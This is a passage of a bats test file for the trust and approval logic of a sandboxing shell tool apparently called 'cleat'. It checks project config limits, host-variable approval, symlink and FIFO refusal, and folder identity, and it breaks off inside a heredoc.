# came from (exclude=x becomes exclude = x). A copy over a limit reads as no
# approval, so the copy a yes would write is measured first: refused, the
# old copy stays and nothing says Applied.
@test "door: a yes whose copy would pass the limits keeps the old copy" {
  local p="$TEST_TEMP/door4" long
  mkdir -p "$p"
  printf '[caps]\nssh\n' > "$p/.cleat"
  approve_cleat "$p"
  long="$(head -c 2039 /dev/zero | tr '\0' a)"
  printf '[caps]\nssh\ngit\n[fork]\nexclude=%s\n' "$long" > "$p/.cleat"
  run _door_within "$p/.cleat" "" cfg
  assert_success
  _person
  _term_size() { printf '100 200'; }
  resolve_caps "$p" <<< "y" > "$TEST_TEMP/door4.out" 2>&1
  run sed $'s/\033\\[[0-9;]*m//g' "$TEST_TEMP/door4.out"
  assert_output --partial "  ! The approved copy would pass a project config's limits. It is not written."
  assert_output --partial "    Limits: 64 KB, 1000 lines, 2 KB a line, 32 box sections, 32 script lines."
  refute_output --partial "Applied"
  refute_output --partial "Could not write"
  run _copy_of "$p"
  assert_output "$(printf '[caps]\nssh')"
  run cap_is_active ssh
  assert_success
  run cap_is_active git
  assert_failure
  # cleat trust says the same and approves nothing.
  run cmd_trust "$p" <<< "y"
  assert_failure
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "The approved copy would pass a project config's limits. It is not written."
  refute_output --partial "Applied"
  run _copy_of "$p"
  assert_output "$(printf '[caps]\nssh')"
}

# B1 of round T2's check: cleat trust lays the payload of a section once and
# the same rows again under every box that gets it: 32 dropped boxes folded
# the bare setup 33 times.
@test "question: cleat trust folds the payload a dropped box gets once" {
  local p="$TEST_TEMP/laid" i
  mkdir -p "$p"
  { printf '[caps]\ngit\n'; for i in 1 2 3; do printf '[box.b%s.setup]\necho own %s\n' "$i" "$i"; done; } > "$p/.cleat"
  approve_cleat "$p"
  printf '[caps]\ngit\n[setup]\necho one is the bare setup é\necho two of it é\n' > "$p/.cleat"
  _person
  _term_size() { printf '30 80'; }
  _cfg_cmd_rows() { printf 'x\n' >> "$TEST_TEMP/laid.calls"; _CFG_ROWS+="                    $1"$'\n'; _cfg_row_one; }
  ( cmd_trust --show "$p" ) > "$TEST_TEMP/laid.out" 2>&1 || true
  # Under the bare group and each of the three boxes, then the file as it
  # waits.
  run grep -c "echo one is the bare setup é" "$TEST_TEMP/laid.out"
  assert_output "5"
  run grep -c "echo two of it é" "$TEST_TEMP/laid.out"
  assert_output "5"
  run grep -c x "$TEST_TEMP/laid.calls"
  assert_output "2"
}

# B2 of round T2's check: below 23 columns a fold leaves a command one
# column a row, which held cleat trust 25 s. cleat trust and --show lay each
# command as one row there, as off a terminal.
@test "question: cleat trust in a window narrower than 23 columns lays a command as one row" {
  local p="$TEST_TEMP/narrowt"
  mkdir -p "$p"
  printf '[caps]\ngit\n[setup]\necho a long command that would fold\n' > "$p/.cleat"
  _person
  _term_size() { printf '30 22'; }
  run cmd_trust --show "$p"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "                    echo a long command that would fold"
  _term_size() { printf '30 23'; }
  run cmd_trust --show "$p"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  refute_output --partial "                    echo a long command that would fold"
}

# B3 of round T2's check: two lists are compared in one pass, never a match
# of each line over the whole other list, which cost the square of a list
# inside the door. 20000 lines against 20000 others took the old loop
# over fifteen seconds on bash 5, the pass a tenth of one.
# The lines of <dir>/a less those of <dir>/b, into <dir>/out.
_nl_one() {                              # <dir>
  _cfg_nl_minus "$(cat "$1/a")" "$(cat "$1/b")" > "$1/out"
}

@test "question: two long lists are compared in one pass" {
  local d="$TEST_TEMP/nl" n
  for n in 20000 2000; do
    mkdir -p "$d/$n"
    { seq 1 "$n" | sed 's/^/new_name_/'; printf 'old_name_7'; } > "$d/$n/a"
    seq 1 "$n" | sed 's/^/old_name_/' > "$d/$n/b"
  done
  run _lin_within _nl_one "$d/20000" "$d/2000"
  assert_success
  run grep -c new_name "$d/20000/out"
  assert_output "20000"
  run grep -c old_name "$d/20000/out"
  assert_output "0"
}

@test "trust: a .cleat swapped for a link keeps the approved copy" {
  local p="$TEST_TEMP/lnk"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '[caps]\ndocker\n' > "$TEST_TEMP/host.cleat"
  rm -f "$p/.cleat"
  ln -s "$TEST_TEMP/host.cleat" "$p/.cleat"
  export CLEAT_TRUST_PROJECT=1
  resolve_caps "$p" > "$TEST_TEMP/lnk.out" 2>&1
  run cap_is_active git
  assert_success
  run cap_is_active docker
  assert_failure
  run cat "$TEST_TEMP/lnk.out"
  assert_output --partial "The box keeps the .cleat you approved."
}

@test "trust: the snapshot leaves no file behind, in TMPDIR or the config folder" {
  local p="$TEST_TEMP/snapclean"
  mkdir -p "$p" "$TEST_TEMP/tmp"
  printf '[caps]\ngit\n' > "$p/.cleat"
  export CLEAT_TRUST_PROJECT=1
  TMPDIR="$TEST_TEMP/tmp" resolve_caps "$p" > "$TEST_TEMP/snapclean.out" 2>&1
  run cap_is_active git
  assert_success
  run ls -A "$TEST_TEMP/tmp"
  assert_output ""
  run bash -c 'ls -A "$1" | grep -E "^\.(snap|stage|old)" || true' _ "$CLEAT_CONFIG_DIR"
  assert_output ""
  run bash -c 'ls -A "$1" | grep -E "^\.(snap|stage|old)" || true' _ "$CLEAT_CONFIG_DIR/approved"
  assert_output ""
}

# ── Host variables a project env file asks for ──────────────────────────────
# A bare KEY in .cleat.env copies a host value into the box, so the set of bare
# names is part of class P. A name resolves by its membership in the names
# the copy approved for that env file.

@test "trust: env-file host variables appear in the question of class P" {
  local p="$TEST_TEMP/vars"
  mkdir -p "$p"
  printf '[caps]\nenv\n' > "$CLEAT_GLOBAL_CONFIG"
  printf '[caps]\ngit\n' > "$p/.cleat"
  printf 'R154_TOKEN\nPLAIN=1\n' > "$p/.cleat.env"
  unset CLEAT_TRUST_PROJECT
  _person
  _BOX=main
  run resolve_caps "$p" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "    Host variables  R154_TOKEN"
  assert_output --partial "    Host access     git"
  refute_output --partial "PLAIN"
}

@test "trust: the env-file names hash is order and repeat free, the caps hash when empty" {
  run _trust_decision_hash "git" ""
  assert_output "$(_caps_list_hash git)"
  local a b
  a="$(_trust_decision_hash "git" "$(printf 'B\nA\n')")"
  b="$(_trust_decision_hash "git" "$(printf 'A\nB\nA\n')")"
  run printf '%s' "$a"
  assert_output "$b"
  run _trust_decision_hash "git" "C"
  refute_output "$a"
}

@test "trust: declining skips host variables and keeps KEY=VALUE lines" {
  local p="$TEST_TEMP/declined"
  mkdir -p "$p"
  printf '[caps]\nenv\n' > "$CLEAT_GLOBAL_CONFIG"
  printf 'R154_DECLINED\nLITERAL=kept\n' > "$p/.cleat.env"
  export R154_DECLINED=host-value
  unset CLEAT_TRUST_PROJECT
  _person
  _cfg_ask() { return 1; }
  _BOX=main
  resolve_caps "$p" > "$TEST_TEMP/declined.out" 2>&1
  resolve_env_args "$p" >> "$TEST_TEMP/declined.out" 2>&1
  run printf '%s\n' "${_RESOLVED_ENV_ARGS[@]+"${_RESOLVED_ENV_ARGS[@]}"}"
  unset R154_DECLINED
  assert_output --partial "LITERAL=kept"
  refute_output --partial "host-value"
  # The question spoke of the names: no second warning follows it (Q6).
  run cat "$TEST_TEMP/declined.out"
  refute_output --partial "Not passing the host variables"
}

@test "trust: an off-terminal start whose only change is a host variable prints two lines" {
  local p="$TEST_TEMP/envonly"
  mkdir -p "$p"
  printf '[caps]\nenv\n' > "$CLEAT_GLOBAL_CONFIG"
  printf 'R154_ENVONLY\nLITERAL=kept\n' > "$p/.cleat.env"
  unset CLEAT_TRUST_PROJECT
  _is_interactive() { return 1; }
  _BOX=main
  resolve_caps "$p" > "$TEST_TEMP/envonly.out" 2>&1
  resolve_env_args "$p" >> "$TEST_TEMP/envonly.out" 2>&1
  run sed $'s/\033\\[[0-9;]*m//g' "$TEST_TEMP/envonly.out"
  assert_line --index 0 "  ! Not applied from .cleat, no terminal to ask: host variables"
  assert_line --index 1 "    Review it at a terminal: cleat trust"
  assert_equal "${#lines[@]}" 2
}

# A3 of round T: a frame too tall for the window prints only the line that
# names cleat trust, so it spoke of no host variable: the env view still
# names the one that is not passed.
@test "trust: a frame too tall for the window still names a host variable that is not passed" {
  local p="$TEST_TEMP/tallenv" i
  mkdir -p "$p"
  printf '[caps]\nenv\n' > "$CLEAT_GLOBAL_CONFIG"
  printf 'CHK_TALLVAR\n' > "$p/.cleat.env"
  { printf '[setup]\n'; for i in $(seq 1 30); do printf 'echo %s\n' "$i"; done; } > "$p/.cleat"
  _person
  _term_size() { printf '10 80'; }
  _BOX=main
  resolve_caps "$p" <<< "n" > "$TEST_TEMP/tallenv.out" 2>&1
  resolve_env_args "$p" >> "$TEST_TEMP/tallenv.out" 2>&1
  run sed $'s/\033\\[[0-9;]*m//g' "$TEST_TEMP/tallenv.out"
  assert_output --partial ".cleat asks for more than fits here. Review it: cleat trust"
  assert_output --partial "Not passing the host variables .cleat.env asks for: CHK_TALLVAR"
}

# A4 of round T: the line of a remembered no spoke of the host variables,
# so the env view names them no more at that start.
@test "trust: a remembered no speaks of the host variables once" {
  local p="$TEST_TEMP/declenv"
  mkdir -p "$p"
  printf '[caps]\nenv\n' > "$CLEAT_GLOBAL_CONFIG"
  printf 'CHK_DECLVAR\n' > "$p/.cleat.env"
  printf '[caps]\ngit\n' > "$p/.cleat"
  _person
  _term_size() { printf '30 80'; }
  _BOX=main
  resolve_caps "$p" <<< "n" > "$TEST_TEMP/declenv.1" 2>&1
  run cat "$TEST_TEMP/declenv.1"
  assert_output --partial "CHK_DECLVAR"
  _CFG_DONE=""
  _CFG_ENV_SAID=""
  _WARNED_PROJECT_ENV=""
  resolve_caps "$p" <<< "n" > "$TEST_TEMP/declenv.2" 2>&1
  resolve_env_args "$p" >> "$TEST_TEMP/declenv.2" 2>&1
  run sed $'s/\033\\[[0-9;]*m//g' "$TEST_TEMP/declenv.2"
  assert_output --partial ".cleat has changes you declined. Review them: cleat trust"
  refute_output --partial "Not passing the host variables"
}

@test "trust: CLEAT_TRUST_PROJECT=1 approves env-file host variables and keeps them" {
  local p="$TEST_TEMP/optin"
  mkdir -p "$p"
  printf '[caps]\nenv\n' > "$CLEAT_GLOBAL_CONFIG"
  printf 'R154_OPTIN\n' > "$p/.cleat.env"
  export R154_OPTIN=optin-value
  _is_interactive() { return 1; }
  _BOX=main
  export CLEAT_TRUST_PROJECT=1
  resolve_caps "$p" > "$TEST_TEMP/optin.out" 2>&1
  resolve_env_args "$p" >> "$TEST_TEMP/optin.out" 2>&1
  run printf '%s\n' "${_RESOLVED_ENV_ARGS[@]+"${_RESOLVED_ENV_ARGS[@]}"}"
  assert_output --partial "R154_OPTIN=optin-value"
  run _cfg_env_names "$p" .cleat.env
  assert_output "R154_OPTIN"
  unset CLEAT_TRUST_PROJECT
  _CFG_DONE=""
  resolve_caps "$p" > "$TEST_TEMP/optin.2" 2>&1
  resolve_env_args "$p" >> "$TEST_TEMP/optin.2" 2>&1
  run printf '%s\n' "${_RESOLVED_ENV_ARGS[@]+"${_RESOLVED_ENV_ARGS[@]}"}"
  unset R154_OPTIN
  assert_output --partial "R154_OPTIN=optin-value"
}

@test "trust: a name added to the env file after the approval does not pass" {
  local p="$TEST_TEMP/added"
  mkdir -p "$p"
  printf '[caps]\nenv\n' > "$CLEAT_GLOBAL_CONFIG"
  printf 'R154_OLD\n' > "$p/.cleat.env"
  approve_cleat "$p"
  printf 'R154_OLD\nR154_NEW\n' > "$p/.cleat.env"
  export R154_OLD=old-value R154_NEW=new-value
  unset CLEAT_TRUST_PROJECT
  _is_interactive() { return 1; }
  _BOX=main
  resolve_caps "$p" > "$TEST_TEMP/added.out" 2>&1
  resolve_env_args "$p" >> "$TEST_TEMP/added.out" 2>&1
  run printf '%s\n' "${_RESOLVED_ENV_ARGS[@]+"${_RESOLVED_ENV_ARGS[@]}"}"
  unset R154_OLD R154_NEW
  assert_output --partial "R154_OLD=old-value"
  refute_output --partial "new-value"
  run cat "$TEST_TEMP/added.out"
  assert_output --partial "host variables"
}

@test "trust: cleat trust --yes approves the host variables an env file asks for" {
  local p="$TEST_TEMP/cmdtrust"
  mkdir -p "$p"
  printf '[caps]\nenv\n' > "$CLEAT_GLOBAL_CONFIG"
  printf '[caps]\ngit\n' > "$p/.cleat"
  printf 'R154_B\nR154_A\n' > "$p/.cleat.env"
  _is_interactive() { return 1; }
  run cmd_trust --yes "$p"
  assert_success
  assert_output --partial "Approved caps: git"
  assert_output --partial "Approved host variables: R154_A, R154_B"
  export R154_A=a-value
  _BOX=main
  unset CLEAT_TRUST_PROJECT
  resolve_caps "$p" > "$TEST_TEMP/cmdtrust.out" 2>&1
  resolve_env_args "$p" >> "$TEST_TEMP/cmdtrust.out" 2>&1
  run printf '%s\n' "${_RESOLVED_ENV_ARGS[@]+"${_RESOLVED_ENV_ARGS[@]}"}"
  unset R154_A
  assert_output --partial "R154_A=a-value"
  run cap_is_active git
  assert_success
}

@test "trust: cleat trust takes a project whose only request is env-file host variables" {
  local p="$TEST_TEMP/envonly"
  mkdir -p "$p"
  printf 'R154_ONLY\n' > "$p/.cleat.env"
  _is_interactive() { return 1; }
  run cmd_trust --yes "$p"
  assert_success
  assert_output --partial "Approved host variables: R154_ONLY"
  refute_output --partial "Approved caps"
  run _cfg_env_names "$p" .cleat.env
  assert_output "R154_ONLY"
  # KEY=VALUE lines alone are nothing to trust.
  mkdir -p "$TEST_TEMP/plainonly"
  printf 'PLAIN=1\n' > "$TEST_TEMP/plainonly/.cleat.env"
  run cmd_trust --yes "$TEST_TEMP/plainonly"
  assert_failure
  assert_output --partial "Nothing to trust"
}

@test "trust: env-file host variables are asked about only when the env cap can be on" {
  local p="$TEST_TEMP/noenvcap"
  mkdir -p "$p"
  printf 'R154_QUIET\n' > "$p/.cleat.env"
  unset CLEAT_TRUST_PROJECT
  _person
  _cfg_ask() { echo PROMPTED; return 1; }
  _BOX=main
  run resolve_caps "$p"
  refute_output --partial "PROMPTED"
  _CLI_CAPS=(env)
  _CFG_DONE=""
  run resolve_caps "$p"
  assert_output --partial "PROMPTED"
}

@test "trust: the host-variable warning names at most five, once per launch" {
  local p="$TEST_TEMP/many"
  mkdir -p "$p"
  printf '[caps]\nenv\n' > "$CLEAT_GLOBAL_CONFIG"
  # A resolve that asks nothing (readonly) does not speak of the names, so
  # the env view's own warning is the one that names them.
  printf 'V1\nV2\nV3\nV4\nV5\nV6\nV7\n' > "$p/.cleat.env"
  unset CLEAT_TRUST_PROJECT
  _is_interactive() { return 1; }
  _BOX=main
  resolve_caps "$p" readonly > "$TEST_TEMP/many.1" 2>&1
  resolve_env_args "$p" > "$TEST_TEMP/many.2" 2>&1
  resolve_caps "$p" readonly > "$TEST_TEMP/many.3" 2>&1
  resolve_env_args "$p" > "$TEST_TEMP/many.4" 2>&1
  run cat "$TEST_TEMP/many.2"
  assert_output --partial "V1, V2, V3, V4, V5"
  assert_output --partial "+2 more"
  refute_output --partial "V6"
  run cat "$TEST_TEMP/many.4"
  refute_output --partial "Not passing"
}

@test "trust: the env snapshot leaves no temp file behind" {
  local p="$TEST_TEMP/envclean"
  mkdir -p "$p" "$TEST_TEMP/tmp"
  printf 'R154_X\nA=1\n' > "$p/.cleat.env"
  TMPDIR="$TEST_TEMP/tmp" _project_env_view "$p/.cleat.env" main
  run printf '%s' "$_PENV_BARE"
  assert_output "R154_X"
  run ls -A "$TEST_TEMP/tmp"
  assert_output ""
  run ls -A "$CLEAT_CONFIG_DIR"
  refute_output --partial ".snap."
}

@test "trust: a box's own env file is decided for that box alone" {
  local p="$TEST_TEMP/boxenv"
  mkdir -p "$p"
  printf '[caps]\nenv\n' > "$CLEAT_GLOBAL_CONFIG"
  printf 'R154_MAIN\n' > "$p/.cleat.env"
  printf 'R154_AZ\n' > "$p/.cleat.az.env"
  export R154_MAIN=main-value R154_AZ=az-value
  unset CLEAT_TRUST_PROJECT
  _is_interactive() { return 1; }
  _BOX=main
  run cmd_trust --yes "$p"
  assert_success
  _BOX=az
  resolve_caps "$p" > "$TEST_TEMP/boxenv.out" 2>&1
  resolve_env_args "$p" >> "$TEST_TEMP/boxenv.out" 2>&1
  run printf '%s\n' "${_RESOLVED_ENV_ARGS[@]+"${_RESOLVED_ENV_ARGS[@]}"}"
  refute_output --partial "az-value"
  refute_output --partial "main-value"
  run cat "$TEST_TEMP/boxenv.out"
  assert_output --partial "no terminal to ask: host variables"
  assert_output --partial "cleat trust"
  _BOX=main
  _CFG_DONE=""
  resolve_caps "$p" > "$TEST_TEMP/boxenv.2" 2>&1
  resolve_env_args "$p" >> "$TEST_TEMP/boxenv.2" 2>&1
  run printf '%s\n' "${_RESOLVED_ENV_ARGS[@]+"${_RESOLVED_ENV_ARGS[@]}"}"
  unset R154_MAIN R154_AZ
  assert_output --partial "R154_MAIN=main-value"
}

@test "trust: a no to a box's own env file still names the command that asks about it" {
  local p="$TEST_TEMP/azno"
  mkdir -p "$p"
  printf '[caps]\nenv\n' > "$CLEAT_GLOBAL_CONFIG"
  printf '[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  printf 'R154_AZNO\n' > "$p/.cleat.az.env"
  export R154_AZNO=az-secret
  _is_interactive() { return 0; }
  _is_tty() { return 0; }
  _BOX=az
  resolve_caps "$p" > "$TEST_TEMP/azno.1" 2>&1 <<< "n"
  resolve_env_args "$p" >> "$TEST_TEMP/azno.1" 2>&1
  _BOX=main
  run cmd_trust "$p" <<< "y"
  assert_success
  _CFG_DONE=""
  _CFG_ENV_SAID=""
  _WARNED_PROJECT_ENV=""
  _PENV_OF=""
  _CFG_ASK_DECLINED=0
  _BOX=az
  resolve_caps "$p" > "$TEST_TEMP/azno.2" 2>&1 <<< "n"
  resolve_env_args "$p" >> "$TEST_TEMP/azno.2" 2>&1
  run printf '%s\n' "${_RESOLVED_ENV_ARGS[@]+"${_RESOLVED_ENV_ARGS[@]}"}"
  unset R154_AZNO
  refute_output --partial "az-secret"
  run sed $'s/\033\\[[0-9;]*m//g' "$TEST_TEMP/azno.2"
  assert_output --partial "changes you declined"
  assert_output --partial "R154_AZNO"
  assert_output --partial "cleat trust az"
}

@test "trust --list: a project approved for env-file host variables turns yellow when a name is added" {
  GREEN='<G>'; YELLOW='<Y>'
  local p="$TEST_TEMP/listenv"
  mkdir -p "$p"
  printf 'R154_LISTED\n' > "$p/.cleat.env"
  approve_cleat "$p"
  cmd_trust --list > "$TEST_TEMP/list.1"
  run grep -F "$p" "$TEST_TEMP/list.1"
  assert_output --partial "<G>"
  refute_output --partial "<Y>"
  printf 'R154_LISTED\nR154_NEW\n' > "$p/.cleat.env"
  cmd_trust --list > "$TEST_TEMP/list.2"
  run grep -F "$p" "$TEST_TEMP/list.2"
  assert_output --partial "<Y>"
}

# ── The approved copy: the canonical form, the store, the snapshot ─────────
# (concept/16, round C of v1.7.0). The canonical form is what the readers
# make of one snapshot. The store is judged by identity. The snapshot is
# refused whole.

_canon_of() {
  _cfg_snapshot "$1" || return 1
  _cfg_canon "$_CFG_SNAP" "$_CFG_SNAP"
  _cfg_snap_drop
}

@test "approved copy: comments, CRLF, a BOM, blank lines, a second header, a reorder and spacing do not change the canonical form" {
  local a="$TEST_TEMP/ca" b="$TEST_TEMP/cb" ca cb
  mkdir -p "$a" "$b"
  printf '[caps]\ngit\nssh\n[resources]\nmemory = 8g\n[setup]\nnpm ci\nmake\n[fork]\nexclude = dist\n' > "$a/.cleat"
  printf '\xef\xbb\xbf# a comment\r\n\r\n[caps]\r\nssh\r\n  [resources]  \nmemory=8g\n[caps]\ngit\n[setup]\n  npm ci\n# between\nmake\n[fork]\nexclude =   dist  \n\n' > "$b/.cleat"
  ca="$(_canon_of "$a")"
  cb="$(_canon_of "$b")"
  run printf '%s' "$cb"
  assert_output "$ca"
  assert_output --partial "memory = 8g"
}

@test "approved copy: a [claude] section of a project file stays out of the copy" {
  local a="$TEST_TEMP/cl" b="$TEST_TEMP/cm" ca cb
  mkdir -p "$a" "$b"
  printf '[caps]\ngit\n' > "$a/.cleat"
  printf '[caps]\ngit\n[claude]\ncleat-section = off\n[box.dev.claude]\ncleat-section = off\n' > "$b/.cleat"
  ca="$(_canon_of "$a")"
  cb="$(_canon_of "$b")"
  run printf '%s' "$cb"
  assert_output "$ca"
  refute_output --partial "claude"
}

@test "approved copy: a reorder of setup lines, an emptied box section and a new box each change the canonical form" {
  local p="$TEST_TEMP/cr" base
  mkdir -p "$p"
  printf '[caps]\ngit\n[setup]\nnpm ci\nmake\n[box.dev.caps]\ndocker\n' > "$p/.cleat"
  base="$(_canon_of "$p")"
  printf '[caps]\ngit\n[setup]\nmake\nnpm ci\n[box.dev.caps]\ndocker\n' > "$p/.cleat"
  run _canon_of "$p"
  refute_output "$base"
  printf '[caps]\ngit\n[setup]\nnpm ci\nmake\n[box.dev.caps]\n' > "$p/.cleat"
  run _canon_of "$p"
  refute_output "$base"
  assert_output --partial "[box.dev.caps]"
  printf '[caps]\ngit\n[setup]\nnpm ci\nmake\n[box.dev.caps]\ndocker\n[box.web.resources]\nmemory = 2g\n' > "$p/.cleat"
  run _canon_of "$p"
  refute_output "$base"
  assert_output --partial "[box.web.resources]"
}

# J4 of the rulings, as round H lands it: the canonical form holds the rm
# capability under its one name, the box ports and the project's [browser]
# (a list as allow = only and its hosts, round B of v1.7.1). A copy that no
# person at a terminal approved holds none of them: an approval without a
# person (the switches, cleat trust --yes, the approval a test helper
# writes) takes them from the copy it replaces.
@test "approved copy: the canonical form holds the rm capability, ports and [browser], a copy without a person none of them" {
  local p="$TEST_TEMP/cj"
  mkdir -p "$p"
  printf '[caps]\ngit\nunsafe-rm\neven-more-dangerous\n[box.dev.caps]\neven-more-dangerous\n[ports]\n3000\n[browser]\norigin = docs.example.com\n[box.dev.ports]\n8080\n' > "$p/.cleat"
  run _canon_of "$p"
  assert_success
  assert_output "$(printf '[caps]\neven-more-dangerous\ngit\n[ports]\n3000\n[browser]\nallow = only\norigin = docs.example.com\n[box.dev.caps]\neven-more-dangerous\n[box.dev.ports]\n8080')"
  approve_cleat "$p"
  run _copy_of "$p"
  assert_output "$(printf '[caps]\ngit\n[box.dev.caps]')"
  _cfg_dir "$p"
  run test -e "$_CFG_D/person"
  assert_failure
}

@test "approved copy: unknown names, invalid values and a bad box name are not in the canonical form" {
  local p="$TEST_TEMP/cu"
  mkdir -p "$p"
  printf '[caps]\ngit\nnotacap\n[resources]\nmemory = lots\ncpus = 2\n[box.Bad.caps]\ndocker\n[box.ok.capss]\ndocker\n' > "$p/.cleat"
  run _canon_of "$p"
  assert_success
  refute_output --partial "notacap"
  refute_output --partial "lots"
  assert_output --partial "cpus = 2"
  refute_output --partial "docker"
  refute_output --partial "Bad"
}

@test "approved copy: the readers read the canonical form as they read the file" {
  local p="$TEST_TEMP/cs" f
  mkdir -p "$p"
  printf '[caps]\ngit\n[resources]\nmemory = 4g\n[box.dev.resources]\ncpus = 1.5\n[setup]\nnpm ci\n[box.dev.caps]\nssh\n[fork]\nexclude = dist\n' > "$p/.cleat"
  f="$TEST_TEMP/canon.cleat"
  _canon_of "$p" > "$f"
  run _read_caps_from_file "$f" dev
  assert_output "ssh"
  run _read_resource_from_file "$f" memory dev
  assert_output "4g"
  run _read_resource_from_file "$f" cpus dev
  assert_output "1.5"
  run _read_setup_from_file "$f" dev
  assert_output "npm ci"
  run _read_section_all_from_file "$f" fork exclude
  assert_output "dist"
}

@test "approved copy: the store is contained when the config folder is inside the workspace, judged by identity" {
  local ws="$TEST_TEMP/dots" alias="$TEST_TEMP/alias"
  mkdir -p "$ws/.config/cleat"
  ln -s "$ws" "$alias"
  CLEAT_CONFIG_DIR="$ws/.config/cleat"
  _CFG_CONT_OF=""
  # The workspace is named by another spelling of the same folder: no text
  # of one path starts with the other.
  run _cfg_containable "$alias"
  assert_failure
  _CFG_CONT_OF=""
  run _cfg_containable "$TEST_TEMP/elsewhere"
  assert_success
}

@test "approved copy: the store is contained when the config folder is under ~/.claude, which every box writes" {
  mkdir -p "$HOME/.claude/inner/cleat" "$TEST_TEMP/proj9"
  CLEAT_CONFIG_DIR="$HOME/.claude/inner/cleat"
  _CFG_CONT_OF=""
  run _cfg_containable "$TEST_TEMP/proj9"
  assert_failure
}

@test "approved copy: the approved folder reached through a link into the workspace is contained" {
  local ws="$TEST_TEMP/wsl"
  mkdir -p "$ws/planted" "$TEST_TEMP/cfgl"
  CLEAT_CONFIG_DIR="$TEST_TEMP/cfgl"
  ln -s "$ws/planted" "$CLEAT_CONFIG_DIR/approved"
  _CFG_CONT_OF=""
  run _cfg_containable "$ws"
  assert_failure
}

@test "approved copy: the snapshot refuses a link, a FIFO and a file over 256 KiB whole" {
  local p="$TEST_TEMP/snap"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$TEST_TEMP/elsewhere.cleat"
  ln -s "$TEST_TEMP/elsewhere.cleat" "$p/.cleat"
  run _cfg_snapshot "$p"
  assert_failure
  rm -f "$p/.cleat"
  mkfifo "$p/.cleat"
  # A FIFO is no regular file: refused before any open, so nothing waits.
  _cfg_snapshot "$p" || true
  run printf '%s' "$_CFG_SNAP_STATE"
  assert_output "refused"
  rm -f "$p/.cleat"
  { printf '[caps]\ngit\n'; head -c 262144 /dev/zero | tr '\0' '#'; printf '\n[box.dev.caps]\n'; } > "$p/.cleat"
  _cfg_snapshot "$p" || true
  run printf '%s' "$_CFG_SNAP_STATE"
  assert_output "over"
  run printf '%s' "$_CFG_SNAP"
  assert_output ""
}

@test "approved copy: no .cleat reads as an empty proposal, a regular file as itself" {
  local p="$TEST_TEMP/snap2"
  mkdir -p "$p"
  _cfg_snapshot "$p"
  run printf '%s' "$_CFG_SNAP_STATE"
  assert_output "absent"
  _cfg_snap_drop
  printf '[caps]\ngit\n' > "$p/.cleat"
  _cfg_snapshot "$p"
  run cat "$_CFG_SNAP"
  assert_output "$(printf '[caps]\ngit')"
  _cfg_snap_drop
}

# Until a folder made now has a birth time later than <second>: a folder
# made, read by the product's own _cfg_folder_id and removed, every 0.1 s and
# at most 30 times. Read by the clock of the disk, never by date.
_birth_passes() {                        # <second>
  local i=0 b
  while [ "$i" -lt 30 ]; do
    mkdir "$TEST_TEMP/birth-probe" || return 1
    b="$(_cfg_folder_id "$TEST_TEMP/birth-probe/.")"
    rmdir "$TEST_TEMP/birth-probe"
    b="${b#*:}"
    b="${b%%.*}"
    if [ -n "$b" ] && [ "$b" -gt "$1" ]; then return 0; fi
    sleep 0.1
    i=$((i + 1))
  done
  echo "no folder was born after second $1 within 30 polls"
  return 1
}

@test "approved copy: another folder at the project's path reads as no approval" {
  local p="$TEST_TEMP/again" st old
  mkdir -p "$p"
  st="$(_cfg_stage "$p")"
  printf '[caps]\ngit\n' > "$st/config"
  _cfg_commit "$p" "$st"
  run _cfg_has_copy "$p"
  assert_success
  # Removed and made again at once: on Linux the new folder often gets the
  # same inode number back. Its birth time differs where the host's stat
  # gives a fraction of a second. The stat of uutils (Ubuntu 26.04) gives
  # whole seconds: there two folders of one second and one inode are one
  # folder by the product's rule (the next test), so the clock passes the
  # second of the old folder first.
  old="$(_cfg_folder_id "$p/.")"
  old="${old#*:}"
  [ -n "$old" ] || skip "this host's stat gives no birth time of a folder"
  case "$old" in
    *.*) ;;
    *)
      run _birth_passes "$old"
      assert_success
      ;;
  esac
  rm -rf "$p"
  mkdir -p "$p"
  run _cfg_has_copy "$p"
  assert_failure
}

# The rule the test above steps around: a folder made again with the inode
# and the birth time of the approved one reads as the same folder. A stat
# that gives whole seconds (uutils, Ubuntu 26.04, measured on 2026-12-21)
# meets it for a folder removed and made again within one second. stat is
# a stand-in that answers the same for both folders.
@test "approved copy: a folder made again with the same inode and the same birth time reads as the same folder" {
  local p="$TEST_TEMP/again3" st
  mkdir -p "$p"
  stat() {
    case "$*" in
      *%i*) printf '4246:1796900000\n' ;;
      *) command stat "$@" ;;
    esac
  }
  st="$(_cfg_stage "$p")"
  printf '[caps]\ngit\n' > "$st/config"
  _cfg_commit "$p" "$st"
  run cat "$_CFG_D/ino"
  assert_output "4246:1796900000"
  rm -rf "$p"
  mkdir -p "$p"
  run _cfg_has_copy "$p"
  assert_success
}

# F2 of the check of round C: a folder with the inode of the approved one is
# still another folder when its birth time differs. stat is a stand-in that
# gives the identity this test sets.
@test "approved copy: the same inode with another birth time reads as no approval" {
  local p="$TEST_TEMP/again2" st
  mkdir -p "$p"
  _ID_BIRTH="1796900000.100000000"
  stat() {
    case "$*" in
      *%i*) printf '4242:%s\n' "$_ID_BIRTH" ;;
      *) command stat "$@" ;;
    esac
  }
  st="$(_cfg_stage "$p")"
  printf '[caps]\ngit\n' > "$st/config"
  _cfg_commit "$p" "$st"
  run cat "$_CFG_D/ino"
  assert_output "4242:1796900000.100000000"
  run _cfg_has_copy "$p"
  assert_success
  _ID_BIRTH="1796900000.200000000"
  run _cfg_has_copy "$p"
  assert_failure
}

# Y3 of the lead's rulings: the identity is the inode and the birth time,
# never the device. A stand-in stat on PATH reads its answers from a file the
# test changes between two starts, each start a process of its own. It
# answers a format with %i in the style of GNU stat (-c) or of BSD stat (-f)
# alone. Every other call goes to the real stat.
_y3_standin() {                          # <gnu|bsd> <device> <inode> <birth or empty>
  mkdir -p "$TEST_TEMP/y3bin"
  printf 'STYLE=%s\nDEV=%s\nINO=%s\nBIRTH=%s\nREAL_STAT=%s\n' "$1" "$2" "$3" "$4" "$(command -v stat)" > "$TEST_TEMP/y3.mode"
  cat > "$TEST_TEMP/y3bin/stat" <<'STANDIN'
#!/bin/sh
. "$Y3_STAT_MODE"
